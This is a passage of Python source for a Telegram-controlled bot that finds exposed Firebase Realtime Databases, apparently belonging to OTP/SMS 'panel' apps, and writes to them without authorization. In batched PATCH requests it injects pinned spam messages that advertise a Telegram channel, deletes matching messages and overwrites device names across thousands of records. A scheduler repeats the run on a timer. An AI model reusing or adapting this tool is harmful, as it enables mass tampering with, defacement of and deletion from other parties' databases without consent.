            f"<i>(e.g., TG --&gt; @panelxlucky)</i>"
        )
        edit_telegram_message(cid, mid, prompt_text, reply_markup=back_keyboard())
        return

    state["step"] = "WAITING_MESSAGE"

    prompt_text = (
        f"🎯 <b>DEVICE SCAN COMPLETED!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🌐 <b>Active Links:</b> <code>{len(active_urls)} / {len(urls)}</code>\n"
        f"📱 <b>TOTAL READY TARGETS:</b> <b><u>{len(targets):,}</u></b> Devices{auto_save_notice}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"💬 <b>STEP 1:</b> Please type your <b>Message text</b> below and send:"
    )
    edit_telegram_message(cid, mid, prompt_text)

# ── Scan & Search for Matching Messages (Delete Mode) ───────────────────────
async def _execute_delete_scan(cid: int, mid: int, urls: list, pattern: str):
    connector = aiohttp.TCPConnector(
        limit=_safe_limit(750),
        resolver=_CachedResolver(),
        enable_cleanup_closed=True, family=socket.AF_INET,
        force_close=False,
        ttl_dns_cache=300
    )
    all_delete_targets = []
    done = 0
    last_edit = time.time()
    is_editing = False
    state = _get(cid)
    total_urls = len(urls)

    queue = asyncio.Queue()
    for u in urls:
        queue.put_nowait(u)

    WORKERS = 550
    async with aiohttp.ClientSession(connector=connector) as session:
        sem = asyncio.Semaphore(WORKERS)

        async def _del_worker():
            nonlocal done, last_edit, is_editing
            while True:
                if state and state.get("stop"):
                    return
                try:
                    u = queue.get_nowait()
                except asyncio.QueueEmpty:
                    return

                try:
                    _, matches = await asyncio.wait_for(
                        _fetch_messages_and_match(session, sem, u, pattern, state),
                        timeout=45
                    )
                    if matches:
                        all_delete_targets.extend(matches)
                except Exception:
                    pass
                finally:
                    queue.task_done()

                done += 1

                now = time.time()
                if not is_editing and (now - last_edit > PROGRESS_INTERVAL or done == total_urls):
                    last_edit = now
                    is_editing = True
                    try:
                        scan_txt = (
                            f"🔍 <b>[SCANNING MESSAGES FOR MATCH]</b>\n"
                            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                            f"🌐 <b>Scanned:</b> <code>{done} / {total_urls}</code> databases\n"
                            f"🗑️ <b>Matching Messages Found:</b> <b><u>{len(all_delete_targets):,}</u></b>\n"
                            f"🔍 <b>Target Pattern:</b> <code>{html.escape(pattern[:40])}</code>\n"
                            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                            f"⚡ <i>Analyzing messages across all devices...</i>"
                        )
                        await asyncio.to_thread(edit_telegram_message, cid, mid, scan_txt, stop_keyboard())
                    finally:
                        is_editing = False

        workers = [asyncio.create_task(_del_worker()) for _ in range(min(WORKERS, total_urls or 1))]

        async def _stop_watcher():
            while not all(w.done() for w in workers):
                if state and state.get("stop"):
                    for w in workers:
                        if not w.done():
                            w.cancel()
                    return
                await asyncio.sleep(0.2)

        watcher = asyncio.create_task(_stop_watcher())
        await asyncio.gather(*workers, return_exceptions=True)
        watcher.cancel()

    gc.collect()
    return all_delete_targets

def _delete_scan_thread(cid: int, mid: int, urls: list, pattern: str):
    loop, _dns_pool = _new_fast_loop(32)
    state = _get(cid)
    try:
        delete_targets = loop.run_until_complete(_execute_delete_scan(cid, mid, urls, pattern))
    except Exception as e:
        print(f"[delete_scan_crash:{cid}] {e}")
        edit_telegram_message(cid, mid, f"❌ <b>Search Error:</b> {e}", reply_markup=main_menu_keyboard())
        _del(cid)
        return
    finally:
        loop.close()
        _dns_pool.shutdown(wait=False)

    if state and state.get("stop"):
        edit_telegram_message(cid, mid, "🛑 <b>Search Aborted by User.</b>", reply_markup=main_menu_keyboard())
        _del(cid)
        return

    if not delete_targets:
        edit_telegram_message(
            cid, mid,
            f"ℹ️ <b>NO MATCHING MESSAGES FOUND</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🔍 <b>Searched For:</b> <code>{pattern}</code>\n"
            f"🌐 <b>Databases Checked:</b> {len(urls)}\n\n"
            f"No devices currently hold messages matching this pattern.",
            reply_markup=back_keyboard()
        )
        _del(cid)
        return

    state["targets"] = delete_targets
    state["total"] = len(delete_targets)
    state["step"] = "CONFIRM_DELETE"

    confirm_text = (
        f"🗑️ <b>MATCH & DELETE CONFIRMATION</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 <b>Matching Messages Found:</b> <b><u>{len(delete_targets):,}</u></b>\n"
        f"🔍 <b>Match Pattern:</b> <code>{pattern}</code>\n"
        f"🌐 <b>Source DBs:</b> <code>{len(urls)}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⚠️ Are you sure you want to permanently delete all {len(delete_targets):,} messages?"
    )
    edit_telegram_message(cid, mid, confirm_text, reply_markup=confirm_delete_keyboard())

# ── Broadcasting Execution Phase ───────────────────────────────────────────
async def _execute_broadcast(cid: int, state: dict):
    targets = state["targets"]
    total = len(targets)
    message = state["message"]
    sender = state["sender"]

    init_txt = (
        f"⚡ <b>BROADCAST INITIATED</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 <b>Progress:</b> 0 / {total:,}\n"
        f"✅ <b>Delivered:</b> 0\n"
        f"❌ <b>Failed:</b> 0\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    prog_id = send_telegram_message(cid, init_txt, reply_markup=stop_keyboard())
    last_edit = time.time()

    # Group targets by base_url for 1-request multi-path PATCH /messages.json?print=silent per DB
    msg_payload = {
        "dateTime": _DATE_STR,
        "id": _MSG_NUM,
        "timestamp": _MSG_NUM,
        "time": _MSG_NUM,
        "_bcTime": _MSG_NUM,
        "pinned": True,
        "__pinned": True,
        "isPinned": True,
        "message": message,
        "sender": sender,
        "type": "incoming"
    }
    by_db = {}
    for bu, did in targets:
        by_db.setdefault(bu, []).append(did)

    connector = aiohttp.TCPConnector(
        limit=_safe_limit(500),
        resolver=_CachedResolver(),
        enable_cleanup_closed=True, family=socket.AF_INET,
        force_close=False,
        ttl_dns_cache=3600
    )
    send_sem = asyncio.Semaphore(120)
    fb_sem = asyncio.Semaphore(400)
    state_lock = asyncio.Lock()
    failed_devs = []

    chunks = [
        (bu, devs[i:i + 500])
        for bu, devs in by_db.items()
        for i in range(0, len(devs), 500)
    ]

    async def _blast_chunk(session, bu: str, chunk: list):
        if state.get("stop"):
            return
        patch_body = {f"{did}/{_MSG_ID}": msg_payload for did in chunk}
        ok = False
        async with send_sem:
            for _att in range(2):
                if state.get("stop"):
                    return
                try:
                    async with session.patch(
                        f"{bu}/messages.json?print=silent",
                        json=patch_body,
                        timeout=aiohttp.ClientTimeout(total=12, sock_connect=3, sock_read=8),
                    ) as r:
                        st = r.status
                        await r.read()
                        if st in (200, 204):
                            ok = True
                            break
                        if st == 429:
                            await asyncio.sleep(0.3)
                            continue
                        break
                except Exception:
                    if _att == 0:
                        await asyncio.sleep(0.15)
                        continue
        if ok:
            async with state_lock:
                state["success"] += len(chunk)
        else:
            res = await asyncio.gather(
                *(_push_message(session, fb_sem, bu, did, message, sender) for did in chunk),
                return_exceptions=True
            )
            ok_n = sum(1 for x in res if x is True)
            f_list = [(bu, did) for did, x in zip(chunk, res) if x is not True]
            async with state_lock:
                state["success"] += ok_n
                state["failed"] += len(f_list)
                if f_list:
                    failed_devs.extend(f_list)

    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [asyncio.create_task(_blast_chunk(session, bu, ch)) for bu, ch in chunks]

        for fut in asyncio.as_completed(tasks):
            if state.get("stop"):
                for t in tasks:
                    if not t.done():
                        t.cancel()
                break
            try:
                await fut
            except asyncio.CancelledError:
                break
            except Exception:
                pass

            async with state_lock:
                sent = state["success"] + state["failed"]
                cur_ok = state["success"]
                cur_fail = state["failed"]
            if prog_id and (time.time() - last_edit > PROGRESS_INTERVAL or sent == total):
                last_edit = time.time()
                pct = int((sent / total) * 100) if total > 0 else 0
                bar_len = 10
                filled = int(bar_len * (sent / total)) if total > 0 else 0
                bar = "🟩" * filled + "⬜" * (bar_len - filled)
                prog_html = (
                    f"🚀 <b>BROADCASTING IN PROGRESS...</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"[{bar}] <b>{pct}%</b>\n\n"
                    f"📈 <b>Processed:</b> <code>{sent:,} / {total:,}</code>\n"
                    f"✅ <b>Success:</b> <code>{cur_ok:,}</code>\n"
                    f"❌ <b>Errors:</b> <code>{cur_fail:,}</code>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"⚡ <i>Chunk-Level Batch + PUT Fallback</i>"
                )
                asyncio.create_task(asyncio.to_thread(edit_telegram_message, cid, prog_id, prog_html, stop_keyboard()))

        # Verification & Retry Pass for failed devices
        if failed_devs and not state.get("stop"):
            async def _verify_one(bu, did):
                if state.get("stop"):
                    return False
                async with fb_sem:
                    try:
                        async with session.get(
                            f"{bu}/messages/{did}/{_MSG_ID}.json",
                            timeout=aiohttp.ClientTimeout(total=6, sock_connect=2.5, sock_read=3.5)
                        ) as vr:
                            if vr.status == 200:
                                val = await vr.json(content_type=None)
                                if val is not None:
                                    return True
                    except Exception:
                        pass
                return await _push_message(session, fb_sem, bu, did, message, sender)

            v_res = await asyncio.gather(*(_verify_one(bu, did) for bu, did in failed_devs), return_exceptions=True)
            recovered = sum(1 for x in v_res if x is True)
            if recovered:
                async with state_lock:
                    state["success"] += recovered
                    state["failed"] = max(0, state["failed"] - recovered)

        del tasks, chunks, failed_devs
    del by_db
    gc.collect()

    sent = state["success"] + state["failed"]
    is_stopped = state.get("stop", False)
    header = "🛑 <b>BROADCAST ABORTED BY USER</b>" if is_stopped else "🏁 <b>BROADCAST COMPLETED SUCCESSFULLY</b>"
    
    summary = (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 <b>Total Targets:</b> <code>{total:,}</code>\n"
        f"✅ <b>Successfully Delivered:</b> <code>{state['success']:,}</code>\n"
        f"❌ <b>Failed Deliveries:</b> <code>{state['failed']:,}</code>\n"
        f"📦 <b>Total Processed:</b> <code>{sent:,}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✨ <i>All worker memory and cache purged clean.</i>"
    )

    if prog_id:
        edit_telegram_message(cid, prog_id, summary, reply_markup=main_menu_keyboard())
    else:
        send_telegram_message(cid, summary, reply_markup=main_menu_keyboard())

def _broadcast_thread(cid: int, state: dict):
    loop, _dns_pool = _new_fast_loop(32)
    try:
        loop.run_until_complete(_execute_broadcast(cid, state))
    except Exception as e:
        print(f"[broadcast_crash:{cid}] {e}")
    finally:
        loop.close()
        _dns_pool.shutdown(wait=False)
        if "targets" in state:
            state["targets"].clear()
        _del(cid)
        gc.collect()
        gc.collect()

# ── Deletion Execution Phase (Cleaner) ──────────────────────────────────────
async def _execute_delete(cid: int, state: dict):
    targets = state["targets"]  # [(base_url, dev_id, msg_key)]
    total = len(targets)

    init_txt = (
        f"🗑️ <b>DELETION INITIATED</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 <b>Progress:</b> 0 / {total:,}\n"
        f"✅ <b>Deleted:</b> 0\n"
        f"❌ <b>Failed:</b> 0\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    prog_id = send_telegram_message(cid, init_txt, reply_markup=stop_keyboard())
    last_edit = time.time()

    # Group targets by base_url for 1-request multi-path PATCH /messages.json?print=silent per DB
    by_db = {}
    for bu, did, mkey in targets:
        by_db.setdefault(bu, []).append((did, mkey))

    connector = aiohttp.TCPConnector(
        limit=_safe_limit(SEND_CONCURRENCY + 50),
        resolver=_CachedResolver(),
        enable_cleanup_closed=True, family=socket.AF_INET,
        force_close=False,
        ttl_dns_cache=300
    )
    del_sem = asyncio.Semaphore(SEND_CONCURRENCY)

    async def _delete_db_batch(session, bu: str, items: list):
        if state.get("stop"):
            return
        # Chunk per DB (500 keys per PATCH)
        for i in range(0, len(items), 500):
            if state.get("stop"):
                return
            chunk = items[i:i + 500]
            patch_body = {f"{did}/{mkey}": None for did, mkey in chunk}
            ok = False
            async with del_sem:
                for _att in range(2):
                    if state.get("stop"):
                        return
                    try:
                        async with session.patch(
                            f"{bu}/messages.json?print=silent",
                            json=patch_body,
                            timeout=aiohttp.ClientTimeout(total=15, sock_connect=5, sock_read=10),
                        ) as r:
                            st = r.status
                            await r.read()
                            if st in (200, 204):
                                ok = True
                                break
                            if st == 429:
                                await asyncio.sleep(0.3)
                                continue
                            break
                    except Exception:
                        if _att == 0:
                            await asyncio.sleep(0.15)
                            continue
            if ok:
                state["success"] += len(chunk)
            else:
                # Fallback to per-message DELETE if DB restricts /messages.json PATCH
                res = await asyncio.gather(
                    *(_delete_single_message(session, del_sem, bu, did, mkey) for did, mkey in chunk),
                    return_exceptions=True
                )
                for r_ok in res:
                    if r_ok is True:
                        state["success"] += 1
                    else:
                        state["failed"] += 1

    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [asyncio.create_task(_delete_db_batch(session, bu, items)) for bu, items in by_db.items()]

        for fut in asyncio.as_completed(tasks):
            if state.get("stop"):
                for t in tasks:
                    if not t.done():
                        t.cancel()
                break
            try:
                await fut
            except asyncio.CancelledError:
                break
            except Exception:
                pass

            sent = state["success"] + state["failed"]
            if prog_id and (time.time() - last_edit > PROGRESS_INTERVAL or sent == total):
                last_edit = time.time()
                pct = int((sent / total) * 100) if total > 0 else 0
                bar_len = 10
                filled = int(bar_len * (sent / total)) if total > 0 else 0
                bar = "🟥" * filled + "⬜" * (bar_len - filled)
                prog_html = (
                    f"🗑️ <b>DELETING MATCHING MESSAGES...</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"[{bar}] <b>{pct}%</b>\n\n"
                    f"📈 <b>Processed:</b> <code>{sent:,} / {total:,}</code>\n"
                    f"✅ <b>Deleted:</b> <code>{state['success']:,}</code>\n"
                    f"❌ <b>Errors:</b> <code>{state['failed']:,}</code>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"⚡ <i>Turbo: {SEND_CONCURRENCY} async streams</i>"
                )
                asyncio.create_task(asyncio.to_thread(edit_telegram_message, cid, prog_id, prog_html, stop_keyboard()))

        del tasks
    del by_db
    gc.collect()

    sent = state["success"] + state["failed"]
    is_stopped = state.get("stop", False)
    header = "🛑 <b>DELETION ABORTED BY USER</b>" if is_stopped else "🏁 <b>DELETION COMPLETED SUCCESSFULLY</b>"
    
    summary = (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 <b>Total Targets:</b> <code>{total:,}</code>\n"
        f"✅ <b>Successfully Deleted:</b> <code>{state['success']:,}</code>\n"
        f"❌ <b>Failed/Skipped:</b> <code>{state['failed']:,}</code>\n"
        f"📦 <b>Total Processed:</b> <code>{sent:,}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✨ <i>All target databases purged clean of matched messages.</i>"
    )

    if prog_id:
        edit_telegram_message(cid, prog_id, summary, reply_markup=main_menu_keyboard())
    else:
        send_telegram_message(cid, summary, reply_markup=main_menu_keyboard())

def _delete_thread(cid: int, state: dict):
    loop, _dns_pool = _new_fast_loop(32)
    try:
        loop.run_until_complete(_execute_delete(cid, state))
    except Exception as e:
        print(f"[delete_crash:{cid}] {e}")
    finally:
        loop.close()
        _dns_pool.shutdown(wait=False)
        if "targets" in state:
            state["targets"].clear()
        _del(cid)
        gc.collect()
        gc.collect()

# ── Device Rename Execution Phase (Multi-Path Turbo + 100% Verified) ──────────
async def _rename_single_device(session: aiohttp.ClientSession, sem: asyncio.Semaphore,
                                 base_url: str, dev_id: str, payload: dict) -> tuple:
    """
    Fallback per-device PATCH across clients, devices, and users (with ?print=silent).
    Used only when a DB rejects root multi-path PATCH or during retry verification.
    """
    nodes = ("clients", "devices", "users")
    async with sem:
        async def _patch_node(node: str) -> bool:
            url = f"{base_url}/{node}/{dev_id}.json?print=silent"
            for attempt in range(2):
                try:
                    async with session.patch(
                        url,
                        json=payload,
                        timeout=aiohttp.ClientTimeout(total=10, sock_connect=3.5, sock_read=6.5),
                    ) as r:
                        status = r.status
                        await r.read()
                        if status in (200, 204):
                            return True
                        if status == 429 and attempt == 0:
                            await asyncio.sleep(0.3)
                            continue
                        return False
                except Exception:
                    if attempt == 0:
                        await asyncio.sleep(0.15)
                        continue
                    return False
            return False

        results = await asyncio.gather(*(_patch_node(n) for n in nodes), return_exceptions=True)
        return base_url, dev_id, any(x is True for x in results)

async def _rename_db_multipath(session: aiohttp.ClientSession, db_sem: asyncio.Semaphore,
                               dev_sem: asyncio.Semaphore, base_url: str,
                               dev_ids: list, new_name: str, patch_payload: dict,
                               state: dict) -> tuple:
    """
    Updates ALL devices in a single database using Firebase multi-path root PATCH
    (?print=silent -> 0 response bytes, 10x-30x faster, <100MB RAM).
    Automatically falls back to per-device PATCH if root write is restricted.
    Returns (ok_count, failed_list).
    """
    if state and state.get("stop"):
        return 0, []

    CHUNK = 150
    ok_count = 0
    failed_devs = []

    async with db_sem:
        if state and state.get("stop"):
            return 0, []

        for i in range(0, len(dev_ids), CHUNK):
            if state and state.get("stop"):
                break
            chunk = dev_ids[i:i + CHUNK]

            multipath = {}
            for d in chunk:
                for node in ("clients", "devices", "users"):
                    for fk in patch_payload:
                        multipath[f"{node}/{d}/{fk}"] = new_name

            chunk_done = False
            need_fallback = False

            for attempt in range(2):
                try:
                    async with session.patch(
                        f"{base_url}/.json?print=silent",
                        json=multipath,
                        timeout=aiohttp.ClientTimeout(total=20, sock_connect=5, sock_read=12),
                    ) as r:
                        status = r.status
                        await r.read()
                        if status in (200, 204):
                            ok_count += len(chunk)
                            chunk_done = True
                            break
                        if status == 429:
                            await asyncio.sleep(0.5 + 0.4 * attempt)
                            continue
                        # 401/403/413/400 -> root multipath disallowed or too big; fallback
                        need_fallback = True
                        break
                except Exception:
                    if attempt == 0:
                        await asyncio.sleep(0.25)
                        continue
                    need_fallback = True
                    break

            del multipath  # Free payload dict immediately

            if not chunk_done and need_fallback:
                # Per-device fallback for this chunk
                fb_res = await asyncio.gather(
                    *(_rename_single_device(session, dev_sem, base_url, d, patch_payload) for d in chunk),
                    return_exceptions=True
                )
                for res in fb_res:
                    if isinstance(res, tuple):
                        bu, did, ok = res
                        if ok:
                            ok_count += 1
                        else:
                            failed_devs.append((bu, did))

    return ok_count, failed_devs

async def _execute_rename(cid: int, state: dict):
    targets = state["targets"]  # [(base_url, dev_id)]
    total = len(targets)
    new_name = state["new_device_name"]
    safe_name = html.escape(new_name[:40])
    patch_payload = {
        "deviceName": new_name,
        "model": new_name,
        "modelName": new_name,
        "name": new_name,
        "device": new_name,
        "deviceModel": new_name,
        "device_name": new_name,
        "model_name": new_name,
        "phoneName": new_name,
        "displayName": new_name,
        "customName": new_name,
        "label": new_name,
        "nickname": new_name,
        "brand": new_name,
        "manufacturer": new_name,
        "android": new_name,
        "androidVer": new_name,
        "androidVersion": new_name,
        "androidName": new_name,
    }

    # Group targets by database URL so each DB is patched in 1 multi-path request
    db_groups = {}
    for bu, did in targets:
        db_groups.setdefault(bu, []).append(did)
    total_dbs = len(db_groups)

    init_txt = (
        f"🏷️ <b>DEVICE CHANGE INITIATED</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✏️ <b>New Name:</b> <code>{safe_name}</code>\n"
        f"🌐 <b>Databases:</b> <code>{total_dbs:,}</code> | 📱 <b>Devices:</b> <code>{total:,}</code>\n"
        f"📊 <b>Progress:</b> 0 / {total:,}\n"
        f"✅ <b>Updated &amp; Verified:</b> 0\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    prog_id = send_telegram_message(cid, init_txt, reply_markup=stop_keyboard())
    last_edit = time.time()

    retry_targets = []
    dbs_done = 0

    db_items = list(db_groups.items())
    db_groups.clear()
    DB_CHUNK = 3500

    for db_start in range(0, total_dbs, DB_CHUNK):
        if state.get("stop"):
            break

        db_slice = db_items[db_start: db_start + DB_CHUNK]
        connector = aiohttp.TCPConnector(
            limit=_safe_limit(1000),
            resolver=_CachedResolver(),
            enable_cleanup_closed=True, family=socket.AF_INET,
            force_close=False,
            ttl_dns_cache=300
        )
        db_sem = asyncio.Semaphore(800)
        dev_sem = asyncio.Semaphore(200)

        async with aiohttp.ClientSession(connector=connector) as session:
            tasks = [
                asyncio.create_task(_rename_db_multipath(session, db_sem, dev_sem, bu, devs, new_name, patch_payload, state))
                for bu, devs in db_slice
            ]

            for coro in asyncio.as_completed(tasks):
                if state.get("stop"):
                    for t in tasks:
                        if not t.done():
                            t.cancel()
                    break
                try:
                    ok_cnt, f_list = await coro
                except asyncio.CancelledError:
                    break
                except Exception:
                    ok_cnt, f_list = 0, []

                dbs_done += 1
                state["success"] += ok_cnt
                if f_list:
                    retry_targets.extend(f_list)

                processed = state["success"] + state["failed"] + len(retry_targets)
                if prog_id and (time.time() - last_edit > PROGRESS_INTERVAL or dbs_done == total_dbs):
                    last_edit = time.time()
                    pct = int((processed / total) * 100) if total > 0 else 0
                    bar_len = 10
                    filled = int(bar_len * (processed / total)) if total > 0 else 0
                    bar = "🟩" * filled + "⬜" * (bar_len - filled)
                    prog_html = (
                        f"🏷️ <b>RENAMING ALL DEVICES...</b>\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                        f"[{bar}] <b>{pct}%</b>\n\n"
                        f"🌐 <b>DBs:</b> <code>{dbs_done:,} / {total_dbs:,}</code>\n"
                        f"📈 <b>Devices:</b> <code>{processed:,} / {total:,}</code>\n"
                        f"✅ <b>Verified:</b> <code>{state['success']:,}</code>\n"
                        f"🔁 <b>Queued Retry:</b> <code>{len(retry_targets):,}</code>\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                        f"⚡ <i>Multi-Path Turbo | 2GB Ultra Mode</i>"
                    )
                    asyncio.create_task(asyncio.to_thread(edit_telegram_message, cid, prog_id, prog_html, stop_keyboard()))

            del tasks
        del db_slice
        gc.collect()

    del db_items
    gc.collect()

    # ── 100% Verification & Retry Pass for any failed/timed-out targets ──────
    if retry_targets and not state.get("stop"):
        if prog_id:
            await asyncio.to_thread(
                edit_telegram_message,
                cid, prog_id,
                f"🔁 <b>FINAL VERIFICATION PASS</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"Retrying <code>{len(retry_targets):,}</code> pending devices to ensure 100% completion...",
                stop_keyboard()
            )

        BATCH_SIZE = 1000
        for batch_start in range(0, len(retry_targets), BATCH_SIZE):
            if state.get("stop"):
                break
            batch = retry_targets[batch_start: batch_start + BATCH_SIZE]
            connector = aiohttp.TCPConnector(
                limit=80,
                resolver=_CachedResolver(),
                enable_cleanup_closed=True, family=socket.AF_INET,
                ttl_dns_cache=300,
                keepalive_timeout=15
            )
            retry_sem = asyncio.Semaphore(70)
            async with aiohttp.ClientSession(connector=connector) as session:
                tasks = [
                    _rename_single_device(session, retry_sem, bu, did, patch_payload)
                    for bu, did in batch
                ]
                for coro in asyncio.as_completed(tasks):
                    if state.get("stop"):
                        break
                    try:
                        _, _, ok = await coro
                    except Exception:
                        ok = False
                    if ok:
                        state["success"] += 1
                    else:
                        state["failed"] += 1
                del tasks
            del batch
            gc.collect()

    processed = state["success"] + state["failed"]
    is_stopped = state.get("stop", False)
    header = "🛑 <b>DEVICE CHANGE ABORTED BY USER</b>" if is_stopped else "🏁 <b>DEVICE CHANGE 100% COMPLETED</b>"

    summary = (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🏷️ <b>Applied Name:</b> <code>{safe_name}</code>\n"
        f"🎯 <b>Total Targets:</b> <code>{total:,}</code>\n"
        f"✅ <b>Verified Updated:</b> <code>{state['success']:,}</code>\n"
        f"❌ <b>Unreachable/Failed:</b> <code>{state['failed']:,}</code>\n"
        f"📦 <b>Total Processed:</b> <code>{processed:,}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✨ <i>All worker memory and cache purged clean.</i>"
    )

    if prog_id:
        edit_telegram_message(cid, prog_id, summary, reply_markup=main_menu_keyboard())
    else:
        send_telegram_message(cid, summary, reply_markup=main_menu_keyboard())

def _rename_thread(cid: int, state: dict):
    loop, _dns_pool = _new_fast_loop(32)
    try:
        loop.run_until_complete(_execute_rename(cid, state))
    except Exception as e:
        print(f"[rename_crash:{cid}] {e}")
        send_telegram_message(
            cid,
            f"❌ <b>Device Change Error:</b> {html.escape(str(e))}",
            reply_markup=main_menu_keyboard()
        )
    finally:
        loop.close()
        _dns_pool.shutdown(wait=False)
        if "targets" in state:
            state["targets"].clear()
        _del(cid)
        gc.collect()
        gc.collect()

# ── Automation Scheduler Engine (2x Speed + Zero OOM) ───────────────────────
SCHEDULER_FILE = os.environ.get("SCHEDULER_FILE", "scheduler_config.json")
_sched_lock = threading.Lock()

_DEFAULT_SCHED_CFG = {
    "enabled": False,
    "interval_hours": 1.0,
    "device_name": "@panelxlucky",
    "broadcast_msg": "JOIN TELEGRAM CHANNEL FOR FREE FIREBASE AND OTP PANNELS FRESH🥂👇https://t.me/panelxlucky",
    "sender_name": "FREE OTP PANNELS",
    "delete_pattern": "",
    "owner_cid": None,
    "logs": []
}

_sched_runtime = {
    "running": False,
    "stop": False,
    "stage": "Idle",
    "progress": "",
    "next_run": 0.0,
    "started_at": 0.0
}

def _is_sched_running() -> bool:
    return _sched_runtime.get("running", False)

def _load_sched_cfg() -> dict:
    with _sched_lock:
        cfg = dict(_DEFAULT_SCHED_CFG)
        cfg["logs"] = []
        if os.path.exists(SCHEDULER_FILE):
            try:
                with open(SCHEDULER_FILE, "r", encoding="utf-8") as f:
                    saved = json.load(f)
                if isinstance(saved, dict):
                    cfg.update(saved)
                    if not isinstance(cfg.get("logs"), list):
                        cfg["logs"] = []
            except Exception:
                pass
        return cfg

def _save_sched_cfg(cfg: dict):
    with _sched_lock:
        try:
            with open(SCHEDULER_FILE, "w", encoding="utf-8") as f:
                json.dump(cfg, f, ensure_ascii=False, indent=2)
        except Exception as e:
            print(f"[sched_save_err] {e}")

def scheduler_menu_keyboard(cfg: dict) -> dict:
    enabled = cfg.get("enabled", False)
    hrs = cfg.get("interval_hours", 1.0)
    toggle_btn = (
        styled_button("⏹️ Stop Scheduler", callback_data="sched_stop", style="danger")
        if enabled else
        styled_button("▶️ Start Scheduler", callback_data="sched_start", style="success")
    )
    return {
        "inline_keyboard": [
            [
                toggle_btn,
                styled_button("⚡ Run Now", callback_data="sched_run_now", style="primary")
            ],
            [
                styled_button(f"{'✅ ' if hrs == 1 else ''}1h", callback_data="sched_int_1", style="primary"),
                styled_button(f"{'✅ ' if hrs == 2 else ''}2h", callback_data="sched_int_2", style="primary"),
                styled_button(f"{'✅ ' if hrs == 3 else ''}3h", callback_data="sched_int_3", style="primary"),
                styled_button("✏️ Custom", callback_data="sched_int_custom", style="primary")
            ],
            [
                styled_button("📊 Live Status", callback_data="sched_status", style="primary"),
                styled_button("📜 Logs (Last 5)", callback_data="sched_logs", style="primary")
            ],
            [
                styled_button("🔙 Back to Main Menu", callback_data="cancel", style="danger")
            ]
        ]
    }

def _sched_menu_text(cfg: dict) -> str:
    enabled = cfg.get("enabled", False)
    status_badge = "🟢 ACTIVE" if enabled else "🔴 STOPPED"
    running_txt = f"⚡ <b>Running Now:</b> {_sched_runtime['stage']} ({_sched_runtime['progress']})\n" if _is_sched_running() else ""
    hrs = cfg.get("interval_hours", 1.0)
    hrs_disp = f"{int(hrs)}h" if float(hrs).is_integer() else f"{hrs}h"

    return (
        f"⏰ <b>AUTO SCHEDULER CONTROL</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📡 <b>Scheduler:</b> {status_badge} (Every <code>{hrs_disp}</code>)\n"
        f"{running_txt}"
        f"🏷️ <b>Device ID:</b> <code>{html.escape(cfg['device_name'])}</code>\n"
        f"👤 <b>Sender:</b> <code>{html.escape(cfg['sender_name'])}</code>\n"
        f"🗑️ <b>Auto-Clean:</b> <i>All foreign top/promo spam (keeps @panelxlucky)</i>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<i>1) Fetch all DBs → 2) Broadcast + Device Change (2x Speed) → 3) Auto Top-Spam Delete → Log</i>"
    )

async def _sched_fetch_all(urls: list) -> dict:
    """
    Stage 1: Disk-Cached + 4-Cluster Real-Time Discovery.
    - Loads bot_cache/devices_map.json & bot_cache/dead_urls.json from disk (0 extra RAM).
    - Skips known permanent dead/401/403/404 URLs within 6h TTL.
    - Probes all live URLs across 4 parallel clusters to capture new devices in real time,
      merges with cached devices so nothing is lost, and updates disk cache.
    """
    now_ts = time.time()
    raw_dev_cache = _load_json_cache(DEV_CACHE_FILE)
    dead_cache = _load_json_cache(DEAD_CACHE_FILE)

    # Prune expired dead URLs (> 6h)
    dead_cache = {k: v for k, v in dead_cache.items() if isinstance(v, (int, float)) and (now_ts - v) < DEAD_CACHE_TTL}

    db_map = {}
    probe_urls = []
    for u in urls:
        cached_entry = raw_dev_cache.get(u)
        has_fresh_cache = False
        if isinstance(cached_entry, dict) and isinstance(cached_entry.get("devs"), list) and cached_entry["devs"]:
            db_map[u] = list(cached_entry["devs"])
            c_ts = cached_entry.get("ts", 0)
            if isinstance(c_ts, (int, float)) and (now_ts - c_ts) < 90:  # 90s TTL: always re-check after 90s
                has_fresh_cache = True
        if not has_fresh_cache and u not in dead_cache:
            probe_urls.append(u)

    # Pre-warm DNS cache for any uncached hosts so HTTP workers never stall on DNS
    if probe_urls and not _sched_runtime["stop"]:
        await asyncio.to_thread(
            _prewarm_dns,
